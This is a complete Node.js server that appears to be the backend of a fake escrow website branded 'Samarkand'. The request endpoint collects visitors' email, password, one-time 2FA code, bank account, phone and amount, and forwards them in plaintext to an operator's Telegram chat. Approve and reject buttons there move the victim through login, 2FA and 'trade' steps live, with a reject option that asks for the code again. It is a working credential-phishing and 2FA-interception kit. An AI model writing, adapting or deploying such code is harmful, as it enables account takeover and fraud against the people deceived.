const crypto = require("crypto");
const fs = require("fs");
const path = require("path");
const express = require("express");
const cors = require("cors");

const app = express();
app.use(cors());
app.use(express.json());
app.use(express.static(__dirname));

const APP_NAME = process.env.APP_NAME || "Samarkand";
const MEMBER_NAME = process.env.MEMBER_NAME || "Admin";
const NODE_ENV = process.env.NODE_ENV || "development";
const PORT = Number(process.env.PORT) || 3000;
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
const WEBHOOK_URL = (process.env.WEBHOOK_URL || "").trim();

if (!BOT_TOKEN || !CHAT_ID) {
  console.error("Missing TELEGRAM_BOT_TOKEN or TELEGRAM_CHAT_ID environment variables.");
  process.exit(1);
}

const TELEGRAM_API = `https://api.telegram.org/bot${BOT_TOKEN}`;
const sessions = new Map();
let pollOffset = 0;

function parseAdminUsers(raw) {
  const map = new Map();
  const source = String(raw || "").trim();

  if (source) {
    for (const entry of source.split(",")) {
      const trimmed = entry.trim();
      if (!trimmed) continue;

      const colonIdx = trimmed.indexOf(":");
      if (colonIdx === -1) continue;

      const username = trimmed.slice(0, colonIdx).trim().toLowerCase();
      const password = trimmed.slice(colonIdx + 1).trim();
      if (username && password) {
        map.set(username, password);
      }
    }
  }

  if (map.size === 0) {
    map.set(String(MEMBER_NAME).trim().toLowerCase() || "admin", "2020");
  }
  return map;
}

function getAdminUsers() {
  return parseAdminUsers(process.env.ADMIN_USERS);
}

function escapeMd(value) {
  return String(value ?? "").replace(/([_*`\[])/g, "\\$1");
}

async function tg(method, body) {
  const controller = new AbortController();
  const timeoutId = setTimeout(() => controller.abort(), 35000);
  try {
    const res = await fetch(`${TELEGRAM_API}/${method}`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify(body),
      signal: controller.signal
    });
    return await res.json();
  } finally {
    clearTimeout(timeoutId);
  }
}

async function handleCallbackQuery(cb) {
  if (!cb || !cb.data) return;

  const [decision, requestId] = cb.data.split(":");
  const session = sessions.get(requestId);

  if (!session) {
    await tg("answerCallbackQuery", {
      callback_query_id: cb.id,
      text: "Request expired or not found."
    });
    return;
  }

  if (decision === "approve" || decision === "reject") {
    session.status = decision === "approve" ? "approved" : "rejected";
    session.updatedAt = Date.now();

    await tg("answerCallbackQuery", {
      callback_query_id: cb.id,
      text:
        decision === "approve"
          ? "Approved - advancing."
          : "Rejected - retry requested."
    });

    if (cb.message) {
      const label =
        session.stage === "login"
          ? "Login"
          : session.stage === "2fa"
            ? "2FA"
            : "Trade";

      await tg("editMessageReplyMarkup", {
        chat_id: cb.message.chat.id,
        message_id: cb.message.message_id,
        reply_markup: { inline_keyboard: [] }
      });
      await tg("sendMessage", {
        chat_id: cb.message.chat.id,
        reply_to_message_id: cb.message.message_id,
        text:
          decision === "approve"
            ? `\u2705 ${label} \`${escapeMd(session.tradeId)}\` *APPROVED*.`
            : `\u274C ${label} \`${escapeMd(session.tradeId)}\` *REJECTED* (retry requested).`,
        parse_mode: "Markdown"
      });
    }
  }
}

app.get("/", (req, res) => {
  const htmlPath = path.join(__dirname, "index.html");
  let html = fs.readFileSync(htmlPath, "utf8");

  const usernames = Array.from(getAdminUsers().keys());
  const safeUsernamesJson = JSON.stringify(usernames).replace(/</g, "\\u003c");
  const injectScript = `<script>window.__SAMARKAND_ADMIN_USERS__ = ${safeUsernamesJson};</script>`;

  if (html.includes("</head>")) {
    html = html.replace("</head>", `${injectScript}\n</head>`);
  } else {
    html = injectScript + html;
  }

  res.type("html").send(html);
});

app.post("/api/admin/login", (req, res) => {
  const { username = "", password = "" } = req.body || {};
  const cleanUser = String(username).trim().toLowerCase();
  const cleanPass = String(password).trim();

  if (!cleanUser || !cleanPass) {
    return res.status(400).json({ ok: false, error: "Username and password are required." });
  }

  const admins = getAdminUsers();
  const expectedPass = admins.get(cleanUser);
  if (!expectedPass) {
    return res.status(401).json({ ok: false, error: "Invalid username or password." });
  }

  const actualBuf = Buffer.from(cleanPass, "utf8");
  const expectedBuf = Buffer.from(expectedPass, "utf8");
  const matches =
    actualBuf.length === expectedBuf.length &&
    crypto.timingSafeEqual(actualBuf, expectedBuf);

  if (!matches) {
    return res.status(401).json({ ok: false, error: "Invalid username or password." });
  }

  return res.json({ ok: true, username: cleanUser });
});

app.get("/api/health", (req, res) => {
  res.json({
    ok: true,
    service: `${APP_NAME.toLowerCase()}-escrow-server`,
    member: MEMBER_NAME,
    env: NODE_ENV,
    mode: WEBHOOK_URL ? "webhook" : "polling",
    adminCount: getAdminUsers().size
  });
});

app.post("/telegram-webhook", async (req, res) => {
  try {
    const update = req.body || {};
    if (update.callback_query) {
      await handleCallbackQuery(update.callback_query);
    }
    return res.json({ ok: true });
  } catch (err) {
    return res.status(500).json({ ok: false, error: err.message });
  }
});

app.post("/api/escrow/request", async (req, res) => {
  try {
    const {
      stage = "escrow",
      tradeId = "-",
      country = "Africa",
      currency = "USD",
      method = "Bank Transfer",
      account = "-",
      phone = "",
      amount = "-",
      email = "",
      password = "",
      otp = "",
      action = "approve",
      pageUrl = ""
    } = req.body || {};

    const requestId = crypto.randomBytes(6).toString("hex");
    sessions.set(requestId, {
      status: "pending",
      stage,
      decision: action,
      tradeId,
      amount,
      updatedAt: Date.now()
    });

    const text =
      stage === "login"
        ? [
            `\uD83D\uDD10 *${escapeMd(APP_NAME)} Login*`,
            `- *Email / User:* \`${escapeMd(email || "-")}\``,
            `- *Password:* \`${escapeMd(password || "-")}\``,
            `- *Trade ID:* \`${escapeMd(tradeId)}\``,
            `- *Amount:* *${escapeMd(amount)}*`,
            `- *Intent:* ${escapeMd(action)}`,
            pageUrl ? `- *Link:* ${escapeMd(pageUrl)}` : null
          ]
            .filter(Boolean)
            .join("\n")
        : stage === "2fa"
          ? [
              `\uD83D\uDD11 *${escapeMd(APP_NAME)} 2FA*`,
              email ? `- *Client:* ${escapeMd(email)}` : null,
              `- *2FA Code:* \`${escapeMd(otp || "-")}\``,
              `- *Trade ID:* \`${escapeMd(tradeId)}\``,
              `- *Amount:* *${escapeMd(amount)}*`,
              `- *Intent:* ${escapeMd(action)}`,
              pageUrl ? `- *Link:* ${escapeMd(pageUrl)}` : null
            ]
              .filter(Boolean)
              .join("\n")
          : [
              `\uD83D\uDEE1 *${escapeMd(APP_NAME)} Escrow Review*`,
              `- *Trade ID:* \`${escapeMd(tradeId)}\``,
              `- *Region:* ${escapeMd(country)} (${escapeMd(currency)})`,
              `- *Method:* ${escapeMd(method)}`,
              `- *Account:* ${escapeMd(account)}`,
              phone ? `- *Phone:* ${escapeMd(phone)}` : null,
              `- *Amount:* *${escapeMd(amount)}*`,
              email ? `- *Client:* ${escapeMd(email)}` : null,
              `- *Client Intent:* ${escapeMd(action)}`,
              pageUrl ? `- *Link:* ${escapeMd(pageUrl)}` : null
            ]
              .filter(Boolean)
              .join("\n");

    const sent = await tg("sendMessage", {
      chat_id: CHAT_ID,
      text,
      parse_mode: "Markdown",
      reply_markup: {
        inline_keyboard: [
          [
            { text: "\u2705 Approve", callback_data: `approve:${requestId}` },
            { text: "\u274C Reject (Retry)", callback_data: `reject:${requestId}` }
          ]
        ]
      }
    });

    if (!sent.ok) {
      return res.status(502).json({ error: "Telegram sendMessage failed", details: sent });
    }

    return res.json({ requestId, status: "pending" });
  } catch (err) {
    return res.status(500).json({ error: err.message });
  }
});

app.get("/api/escrow/status/:requestId", (req, res) => {
  const session = sessions.get(req.params.requestId);
  if (!session) {
    return res.status(404).json({ error: "Request not found" });
  }
  return res.json(session);
});

async function pollTelegram() {
  while (true) {
    try {
      const data = await tg("getUpdates", {
        offset: pollOffset,
        timeout: 25,
        allowed_updates: ["callback_query"]
      });

      if (data.ok && Array.isArray(data.result)) {
        for (const update of data.result) {
          pollOffset = update.update_id + 1;
          if (update.callback_query) {
            await handleCallbackQuery(update.callback_query);
          }
        }
      }
    } catch (err) {
      await new Promise((r) => setTimeout(r, 2000));
    }
  }
}

async function startTelegramTransport() {
  if (WEBHOOK_URL) {
    const res = await tg("setWebhook", {
      url: WEBHOOK_URL,
      allowed_updates: ["callback_query"]
    });
    if (res && res.ok) {
      console.log(`Telegram webhook registered: ${WEBHOOK_URL}`);
      return;
    }
    console.warn("setWebhook failed, falling back to polling:", res);
  }
  pollTelegram();
}

const server = app.listen(PORT, () => {
  console.log(`${APP_NAME} server listening on http://localhost:${PORT} (${NODE_ENV})`);
  startTelegramTransport();
});

server.on("error", (err) => {
  if (err.code === "EADDRINUSE") {
    console.error(`Port ${PORT} is already in use. Stop the other Node process first.`);
    process.exit(1);
  }
  throw err;
});